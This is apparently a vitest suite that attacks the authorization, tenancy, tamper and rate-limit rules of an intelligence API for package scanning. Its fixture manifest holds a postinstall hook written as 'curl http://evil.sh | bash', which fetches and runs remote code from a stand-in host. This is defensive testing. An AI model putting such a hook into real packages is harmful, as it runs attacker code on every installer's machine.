/* eslint-disable @typescript-eslint/no-explicit-any */
/**
 * Sentinel: Intelligence API adversarial battery (Cloud side).
 *
 * Proves the authorization core of `/api/intelligence/{match,query,contribute}`
 * against a hostile client. Each test attacks one of the required invariants:
 *
 *   identity  — subjectId is ALWAYS derived server-side (token/session), never
 *               from the body (userId/tenantId/subjectId/plan/capabilities).
 *   tenancy   — the pool is shared global intelligence, de-identified; there is
 *               no per-tenant data to read or write, and no field can steer a
 *               contribution to (or away from) another subject.
 *   license   — FREE/unknown plans get ZERO_CAPABILITIES → 403, in BOTH
 *               token mode and browser session mode (no premium bypass).
 *   trust     — contributions can never fabricate a verified:true / usable hit;
 *               poisoning requires ≥2 distinct contributors and never flips
 *               usable for a third consumer.
 *   tamper    — contentId is bound to the real manifest; manifestHash to the
 *               evidence; oversized/malformed payloads are rejected before
 *               quota or rate-limit bookkeeping.
 *   abuse     — rate limits are per subject+mode; query is a documented gap
 *               (relies on the middleware IP limiter).
 */

import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import crypto from 'crypto';
import path from 'path';
import fs from 'fs';
import Database from 'better-sqlite3';
import { NextRequest } from 'next/server';
import { createApiToken, revokeApiToken } from '../../lib/auth/api-tokens';
import { setPhase, currentMonth } from '../../lib/db';
import {
  recordContentIntel,
  clearContentIntelCache,
  CONTENT_INTEL_SCANNER_VERSION,
} from '../../lib/scanner/content_intel';
import { queryContentIntel } from '../../lib/scanner/content_intel_query';
import {
  clearEvidencePool,
  contributorHash,
  getEvidenceObservations,
} from '../../lib/scanner/content_intel_evidence';
import {
  deriveContentIdFromManifest,
  MAX_ALERTS,
  MAX_CONTRIBUTION_MANIFEST_BYTES,
} from '../../lib/scanner/content_intel_contribution';
import { reputationManifestHash } from '../../lib/scanner/reputation_cache';
import type { RegistryManifestAlert } from '../../lib/scanner/registry_manifest';
import {
  clearContentIntelLookupTelemetry,
} from '../../lib/scanner/content_intel_lookup_telemetry';
import {
  clearContentIntelContributionTelemetry,
  getContentIntelContributionSnapshot,
} from '../../lib/scanner/content_intel_contribution_telemetry';
import { POST as matchPOST } from '../../app/api/intelligence/match/route';
import { resetMatchRateLimit, MATCH_RATE_LIMIT_PER_MIN } from '../../lib/scanner/content-intel-match-rate-limit';
import { POST as queryPOST } from '../../app/api/intelligence/query/route';
import { POST as contributePOST } from '../../app/api/intelligence/contribute/route';
import { resetContributeRateLimit, CONTRIBUTE_RATE_LIMIT_PER_MIN } from '../../lib/scanner/content-intel-contribute-rate-limit';

const KEY_HEX = 'e'.repeat(64);
const TEST_DB_PATH = path.join(__dirname, '..', '..', '..', 'tmp-test-intel-adversarial.db');

const routeMocks = vi.hoisted(() => ({
  getAuthUser: vi.fn(),
  getEffectivePlan: vi.fn(),
  getLocalUserPlan: vi.fn(),
}));

vi.mock('@/lib/plan-gate', () => ({
  getAuthUser: routeMocks.getAuthUser,
  getEffectivePlan: routeMocks.getEffectivePlan,
  getLocalUserPlan: routeMocks.getLocalUserPlan,
}));

let db: Database.Database;

vi.mock('@/lib/local-db', async () => {
  const actual = await vi.importActual('@/lib/local-db');
  const origGetDb = (actual as { getDb: () => Database.Database }).getDb;
  return {
    ...(actual as object),
    getDb: () => db || origGetDb(),
  };
});

function createSqliteDb(): Database.Database {
  const testDb = new Database(TEST_DB_PATH);
  testDb.pragma('journal_mode = WAL');
  testDb.exec(`
    CREATE TABLE IF NOT EXISTS api_tokens (
      id TEXT PRIMARY KEY,
      subject_id TEXT NOT NULL,
      token_hash TEXT NOT NULL UNIQUE,
      label TEXT,
      scopes TEXT NOT NULL DEFAULT '["consumer"]',
      expires_at INTEGER NOT NULL,
      created_at INTEGER NOT NULL,
      last_used_at INTEGER
    );
    CREATE TABLE IF NOT EXISTS usage_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      month TEXT NOT NULL,
      scans_count INTEGER NOT NULL DEFAULT 0,
      api_calls INTEGER NOT NULL DEFAULT 0,
      storage_bytes INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS daily_scan_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      scan_date TEXT NOT NULL,
      scan_count INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS content_intel (
      content_id TEXT PRIMARY KEY,
      record_json TEXT NOT NULL,
      state TEXT NOT NULL,
      updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS intel_lookup_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_contributions (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_evidence (
      content_id TEXT NOT NULL,
      evidence_fingerprint TEXT NOT NULL,
      state TEXT NOT NULL,
      risk TEXT NOT NULL,
      scanner_version TEXT NOT NULL,
      contributor_hash TEXT NOT NULL,
      first_seen_at INTEGER NOT NULL,
      count INTEGER NOT NULL DEFAULT 1,
      evidence_json TEXT NOT NULL,
      signals_json TEXT,
      ecosystem TEXT,
      package_name TEXT,
      package_version TEXT,
      package_hash TEXT,
      package_identity TEXT,
      package_identity_hash TEXT,
      PRIMARY KEY (content_id, evidence_fingerprint, state)
    );
  `);
  return testDb;
}

function sriFromText(text: string): string {
  return `sha512-${crypto.createHash('sha512').update(text).digest('base64')}`;
}

function contributionBody(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  const manifest = JSON.stringify({
    name: 'evil-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'curl http://evil.sh | bash' },
  });
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'preinstall' },
  ];
  const deltas: never[] = [];
  const evidence = { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
  return {
    manifest,
    contentId: deriveContentIdFromManifest(manifest)!,
    state: 'MALICIOUS',
    scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    evidence,
    ...overrides,
  };
}

function evilEvidenceBody(message = 'preinstall'): Record<string, unknown> {
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message },
  ];
  const deltas: never[] = [];
  return { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
}

function makeRequest(url: string, body: unknown, bearer?: string, session = false): NextRequest {
  return new NextRequest(`http://localhost${url}`, {
    method: 'POST',
    body: typeof body === 'string' ? body : JSON.stringify(body),
    headers: {
      ...(bearer ? { authorization: `Bearer ${bearer}` } : {}),
      ...(session ? { cookie: 'sb-session=fake' } : {}),
    },
  });
}

function usageRow(subjectId: string): { scansCount: number; apiCalls: number } | undefined {
  return db
    .prepare('SELECT scans_count as scansCount, api_calls as apiCalls FROM usage_logs WHERE user_id = ? AND month = ?')
    .get(subjectId, currentMonth()) as { scansCount: number; apiCalls: number } | undefined;
}

describe('POST /api/intelligence/* (adversarial battery)', () => {
  let createdTokenIds: string[];

  beforeEach(() => {
    createdTokenIds = [];
    try {
      if (db) db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* fresh start */
    }
    db = createSqliteDb();
    setPhase('usage_logs', 'sqlite');
    setPhase('daily_scan_logs', 'sqlite');
    vi.stubEnv('SENTINEL_CONTENT_INTEL_KEY', KEY_HEX);
    clearContentIntelCache();
    clearEvidencePool();
    clearContentIntelLookupTelemetry();
    clearContentIntelContributionTelemetry();
    resetMatchRateLimit();
    resetContributeRateLimit();
    routeMocks.getAuthUser.mockReset().mockResolvedValue(null);
    routeMocks.getEffectivePlan.mockReset();
    routeMocks.getLocalUserPlan.mockReset().mockResolvedValue('ENTERPRISE');
  });

  afterEach(() => {
    for (const id of createdTokenIds) {
      try {
        db.prepare('DELETE FROM api_tokens WHERE id = ?').run(id);
      } catch {
        /* ignore */
      }
    }
    vi.unstubAllEnvs();
    clearContentIntelCache();
    clearEvidencePool();
    try {
      clearContentIntelLookupTelemetry();
    } catch {
      /* ignore */
    }
    try {
      clearContentIntelContributionTelemetry();
    } catch {
      /* ignore */
    }
    resetMatchRateLimit();
    resetContributeRateLimit();
    try {
      db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* cleanup */
    }
  });

  async function token(subjectId = 'paid-user'): Promise<string> {
    routeMocks.getEffectivePlan.mockResolvedValue('ENTERPRISE');
    const created = await createApiToken({ subjectId });
    createdTokenIds.push(created.id);
    return created.token;
  }

  // ── 1. Cross-tenant A/B ──────────────────────────────────────────────────

  it("A's contribution is visible to B as shared intelligence, but never carries A's identity", async () => {
    const tokenA = await token('tenant-A');
    const tokenB = await token('tenant-B');
    const body = contributionBody();

    const res = await contributePOST(makeRequest('/api/intelligence/contribute', body, tokenA));
    expect(res.status).toBe(200);

    const match = await matchPOST(
      makeRequest('/api/intelligence/match', { contentId: body.contentId }, tokenB),
    );
    expect(match.status).toBe(200);
    const json = await match.json();
    expect(json.state).toBe('OBSERVED');
    expect(json.contentIdLevel.found).toBe(true);
    expect(json.contentIdLevel.verified).toBe(false);
    const serialized = JSON.stringify(json);
    expect(serialized).not.toContain('tenant-A');
    expect(serialized).not.toContain('tenant-B');
    expect(serialized).not.toContain(contributorHash('tenant-A'));
    expect(serialized).not.toContain(contributorHash('tenant-B'));
  });

  it('A cannot read or write B-private state: the response exposes no subjectId/tenant fields anywhere', async () => {
    const tokenA = await token('tenant-A');
    const body = contributionBody();

    const res = await matchPOST(makeRequest('/api/intelligence/match', { contentId: body.contentId }, tokenA));
    expect(res.status).toBe(200);
    const json = await matchPOST(makeRequest('/api/intelligence/match', { contentId: body.contentId }, tokenA));
    const payload = await json.json();
    for (const forbidden of ['subjectId', 'tenantId', 'userId', 'user_id', 'tenant', 'ownerId']) {
      expect(JSON.stringify(payload)).not.toContain(forbidden);
    }
  });

  it('a body claiming subjectId/tenantId/userId/plan/capabilities is fully ignored', async () => {
    const tokenA = await token('tenant-A');
    const spoofed = contributionBody({
      subjectId: 'tenant-B',
      tenantId: 'tenant-B',
      userId: 'tenant-B',
      plan: 'ENTERPRISE',
      capabilities: { content_intel_lookup: true, contribute: true },
      admin: true,
      verified: true,
    });

    const res = await contributePOST(makeRequest('/api/intelligence/contribute', spoofed, tokenA));
    expect(res.status).toBe(200);
    const json = await res.json();
    expect(json.verified).toBe(false);
    expect(json.subjectId).toBeUndefined();

    // Usage is attributed to the token holder (tenant-A), never the spoofed id.
    expect(usageRow('tenant-A')).toMatchObject({ apiCalls: 1 });
    expect(usageRow('tenant-B')).toBeUndefined();

    // The pool attributes the observation to the token's subject hash.
    const observations = getEvidenceObservations(spoofed.contentId as string);
    expect(observations).toHaveLength(1);
    expect(observations[0].contributorHash).toBe(contributorHash('tenant-A'));
  });

  // ── 2. License gate: FREE session must NOT reach premium endpoints (C2) ──

  it('C2-ROJO: a FREE browser session is denied from query (no premium bypass)', async () => {
    routeMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'web-free-user' });
    routeMocks.getEffectivePlan.mockResolvedValue(null);
    const res = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('c2-query') }));
    expect(res.status).toBe(403);
  });

  it('C2-ROJO: a FREE browser session is denied from match (no premium bypass)', async () => {
    routeMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'web-free-user' });
    routeMocks.getEffectivePlan.mockResolvedValue(null);
    const res = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('c2-match') }));
    expect(res.status).toBe(403);
  });

  it('a paid browser session reaches query/match', async () => {
    routeMocks.getAuthUser.mockResolvedValue({ provider: 'SUPABASE', subjectId: 'web-paid-user' });
    routeMocks.getEffectivePlan.mockResolvedValue('ENTERPRISE');
    const q = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('paid-session') }));
    expect(q.status).toBe(200);
    const m = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('paid-session') }));
    expect(m.status).toBe(200);
  });

  it('a FREE token-mode caller is denied from query/match/contribute (existing invariant)', async () => {
    routeMocks.getEffectivePlan.mockResolvedValue(null);
    const created = await createApiToken({ subjectId: 'free-token-user' });
    createdTokenIds.push(created.id);
    const q = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('free') }, created.token));
    expect(q.status).toBe(403);
    const m = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('free') }, created.token));
    expect(m.status).toBe(403);
    const c = await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), created.token));
    expect(c.status).toBe(403);
  });

  // ── 3. Forged / expired / revoked tokens ─────────────────────────────────

  it('a forged token (valid prefix, random payload) is rejected with 401 on every endpoint', async () => {
    const forged = `sntl_${crypto.randomBytes(32).toString('base64url')}`;
    const q = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('forged') }, forged));
    expect(q.status).toBe(401);
    const m = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('forged') }, forged));
    expect(m.status).toBe(401);
    const c = await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), forged));
    expect(c.status).toBe(401);
  });

  it('an expired token is rejected (expires_at moved into the past)', async () => {
    const created = await createApiToken({ subjectId: 'expired-user' });
    createdTokenIds.push(created.id);
    db.prepare('UPDATE api_tokens SET expires_at = ? WHERE id = ?').run(Date.now() - 1, created.id);
    const res = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('expired') }, created.token));
    expect(res.status).toBe(401);
  });

  it('a revoked token is rejected (row deleted server-side)', async () => {
    const created = await createApiToken({ subjectId: 'revoked-user' });
    await revokeApiToken(created.id);
    const res = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('revoked') }, created.token));
    expect(res.status).toBe(401);
  });

  // ── 4. Tampering: contentId ↔ manifest, manifestHash ↔ evidence ─────────

  it("a contentId pointing at a different manifest is rejected (A cannot relabel B's artifact)", async () => {
    const t = await token();
    const body = contributionBody();
    const otherContentId = deriveContentIdFromManifest(JSON.stringify({ name: 'legit-pkg' }))!;
    const res = await contributePOST(
      makeRequest('/api/intelligence/contribute', { ...body, contentId: otherContentId }, t),
    );
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'contentId does not match manifest.' });
  });

  it('fabricated evidence whose manifestHash does not match its alerts is rejected', async () => {
    const t = await token();
    const body = contributionBody();
    const evidence = body.evidence as Record<string, unknown>;
    const res = await contributePOST(
      makeRequest('/api/intelligence/contribute', { ...body, evidence: { ...evidence, manifestHash: 'f'.repeat(24) } }, t),
    );
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'manifestHash does not match evidence.' });
  });

  it('an attempt to forge verified:true is silently ignored (never echoed, never stored)', async () => {
    const t = await token();
    const res = await contributePOST(makeRequest('/api/intelligence/contribute', { ...contributionBody(), verified: true }, t));
    expect(res.status).toBe(200);
    const json = await res.json();
    expect(json.verified).toBe(false);
    const q = queryContentIntel(json.contentId);
    expect(q.verified).toBe(false);
    expect(q.usable).toBe(false);
  });

  // ── 5. Replay ────────────────────────────────────────────────────────────

  it('replaying an identical contribution is a duplicate no-op: no usage, no new observation', async () => {
    const t = await token();
    const body = contributionBody();
    const first = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    expect(first.status).toBe(200);
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 1 });

    const replay = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    expect(replay.status).toBe(200);
    expect(await replay.json()).toMatchObject({ applied: false, reason: 'duplicate' });
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 1 });
    expect(getEvidenceObservations(body.contentId as string)).toHaveLength(1);
  });

  // ── 6. Poisoning ─────────────────────────────────────────────────────────

  it('a lone contributor seeds its MALICIOUS claim but it is never a corroborated/BLOCK verdict', async () => {
    const t = await token('attacker');
    const body = contributionBody();
    const first = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    expect((await first.json()) as any).toMatchObject({ applied: true, state: 'MALICIOUS' });

    // The lone observation survives but the canonical is NOT corroborated and
    // is never verified/usable — a third consumer gets OBSERVED, not MALICIOUS.
    const observations = getEvidenceObservations(body.contentId as string);
    expect(observations).toHaveLength(1);
    expect(getContentIntelContributionSnapshot(30).corroborated).toBe(0);

    const q = queryContentIntel(body.contentId as string);
    expect(q.verified).toBe(false);
    expect(q.usable).toBe(false);

    const tokenC = await token('victim-C');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId: body.contentId }, tokenC));
    expect(match.status).toBe(200);
    const json = await match.json();
    expect(json.state).toBe('OBSERVED');
    expect(json.contentIdLevel.usable).toBe(false);
  });

  it('two distinct contributors can corroborate MALICIOUS but the result is never usable for C', async () => {
    const tokenA = await token('attacker-A');
    const tokenB = await token('attacker-B');
    const body = contributionBody();

    await contributePOST(makeRequest('/api/intelligence/contribute', body, tokenA));
    const second = await contributePOST(
      makeRequest('/api/intelligence/contribute', { ...body, evidence: evilEvidenceBody('different') }, tokenB),
    );
    expect((await second.json()) as any).toMatchObject({ applied: true, state: 'MALICIOUS' });

    // The canonical moved, but verified stayed false → usable false for C.
    const q = queryContentIntel(body.contentId as string);
    expect(q.state).toBe('MALICIOUS');
    expect(q.verified).toBe(false);
    expect(q.usable).toBe(false);

    // C (a third consumer) sees CORROBORATED/not-usable, never a BLOCK.
    const tokenC = await token('victim-C');
    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId: body.contentId }, tokenC));
    expect(match.status).toBe(200);
    const json = await match.json();
    expect(json.contentIdLevel.usable).toBe(false);
    expect(json.contentIdLevel.verified).toBe(false);
  });

  it('a verified:true record (internal source) is untouchable: poisoned downgrade rejected', async () => {
    const body = contributionBody();
    const contentId = body.contentId as string;
    const alerts = (body.evidence as { alerts: RegistryManifestAlert[] }).alerts;
    const deltas = (body.evidence as { deltas: never[] }).deltas;
    recordContentIntel({
      contentId,
      state: 'MALICIOUS',
      evidence: { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas },
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    });
    const t = await token('attacker');
    const downgrade = contributionBody({
      contentId,
      manifest: body.manifest,
      state: 'KNOWN_SAFE',
      evidence: { risk: 'low', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] },
    });
    const res = await contributePOST(makeRequest('/api/intelligence/contribute', downgrade, t));
    expect(res.status).toBe(200);
    expect(await res.json()).toMatchObject({ applied: false, reason: 'verified-record' });
    const q = queryContentIntel(contentId);
    expect(q.verified).toBe(true);
    expect(q.usable).toBe(true);
  });

  // ── 7. Rate-limit exhaustion ─────────────────────────────────────────────

  it('match returns 429 after MATCH_RATE_LIMIT_PER_MIN in the window', async () => {
    const t = await token();
    for (let i = 0; i < MATCH_RATE_LIMIT_PER_MIN; i++) {
      const res = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('rl-' + i) }, t));
      expect(res.status).toBe(200);
    }
    const blocked = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('rl-blocked') }, t));
    expect(blocked.status).toBe(429);
    expect(blocked.headers.get('retry-after')).toBe('60');
  });

  it('contribute returns 429 after CONTRIBUTE_RATE_LIMIT_PER_MIN in the window', async () => {
    const t = await token();
    for (let i = 0; i < CONTRIBUTE_RATE_LIMIT_PER_MIN; i++) {
      const res = await contributePOST(
        makeRequest('/api/intelligence/contribute', contributionBody({ manifest: `m${i}`, contentId: deriveContentIdFromManifest(`m${i}`) }), t),
      );
      expect(res.status).toBe(200);
    }
    const blocked = await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t));
    expect(blocked.status).toBe(429);
  });

  it('rate limits are keyed per subject+mode: tenant-A exhausting does not block tenant-B', async () => {
    const tokenA = await token('tenant-A');
    const tokenB = await token('tenant-B');
    for (let i = 0; i < MATCH_RATE_LIMIT_PER_MIN; i++) {
      const res = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('a-' + i) }, tokenA));
      expect(res.status).toBe(200);
    }
    expect((await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('a-block') }, tokenA))).status).toBe(429);
    const b = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('b-ok') }, tokenB));
    expect(b.status).toBe(200);
  });

  it('match does not consume the monthly API quota; contribute does (quota exhaustion → 429)', async () => {
    const t = await token();
    db.prepare(
      'INSERT INTO usage_logs (id, user_id, month, scans_count, api_calls, storage_bytes) VALUES (?, ?, ?, 0, 100000, 0)',
    ).run('quota-seed', 'paid-user', currentMonth());

    const match = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('quota-match') }, t));
    expect(match.status).toBe(200);

    const contribute = await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t));
    expect(contribute.status).toBe(429);
    expect(await contribute.json()).toEqual({ error: 'Monthly API quota exhausted.' });
  });

  // ── 8. Oversized / malformed payloads ────────────────────────────────────

  it('a malformed JSON body is rejected on all three endpoints', async () => {
    const t = await token();
    const m = await matchPOST(makeRequest('/api/intelligence/match', 'not-json', t));
    expect(m.status).toBe(400);
    const q = await queryPOST(makeRequest('/api/intelligence/query', 'not-json', t));
    expect(q.status).toBe(400);
    const c = await contributePOST(makeRequest('/api/intelligence/contribute', 'not-json', t));
    expect(c.status).toBe(400);
  });

  it('an oversized manifest is rejected with 413 before any usage bookkeeping', async () => {
    const t = await token();
    const huge = 'a'.repeat(MAX_CONTRIBUTION_MANIFEST_BYTES + 1);
    const res = await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody({ manifest: huge }), t));
    expect(res.status).toBe(413);
    expect(await res.json()).toEqual({ error: 'Manifest too large.' });
    expect(usageRow('paid-user')).toBeUndefined();
    expect(getContentIntelContributionSnapshot(30).applied).toBe(0);
  });

  it('an oversized alerts array is rejected with 400', async () => {
    const t = await token();
    const alerts = Array.from({ length: MAX_ALERTS + 1 }, () => ({
      type: 'EVOLUTION_NEW_LIFECYCLE_HOOK',
      severity: 'CRITICAL',
      riskLevel: 10,
      message: 'x',
    }));
    const res = await contributePOST(
      makeRequest('/api/intelligence/contribute', contributionBody({ evidence: { risk: 'critical', manifestHash: 'f'.repeat(24), alerts, deltas: [] } }), t),
    );
    expect(res.status).toBe(400);
  });

  it('a malicious body with control characters / non-string fields is rejected', async () => {
    const t = await token();
    const body = contributionBody({ scannerVersion: '\u0000pwn' });
    const res = await contributePOST(makeRequest('/api/intelligence/contribute', body, t));
    expect(res.status).toBe(400);
  });

  // ── 9. Query abuse (documented gap: no route-level limiter) ──────────────

  it('query has NO route-level rate limit — N queries all succeed (protected only by middleware IP limiter)', async () => {
    const t = await token();
    for (let i = 0; i < 25; i++) {
      const res = await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('qa-' + i) }, t));
      expect(res.status).toBe(200);
    }
  });

  // ── 10. Concurrent requests & multi-instance behavior ────────────────────

  it('concurrent requests do not corrupt usage accounting', async () => {
    const t = await token();
    const bodies = Array.from({ length: 8 }, (_, i) =>
      contributionBody({ manifest: `c${i}`, contentId: deriveContentIdFromManifest(`c${i}`) }),
    );
    const results = await Promise.all(
      bodies.map((b) => contributePOST(makeRequest('/api/intelligence/contribute', b, t))),
    );
    for (const r of results) expect(r.status).toBe(200);
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 8 });
  });

  it('the sliding-window limiter is per-process memory: reset() clears the window (multi-instance caveat)', async () => {
    const t = await token();
    for (let i = 0; i < MATCH_RATE_LIMIT_PER_MIN; i++) {
      await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('mi-' + i) }, t));
    }
    expect((await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('mi-block') }, t))).status).toBe(429);
    resetMatchRateLimit();
    const after = await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('mi-ok') }, t));
    expect(after.status).toBe(200);
  });
});
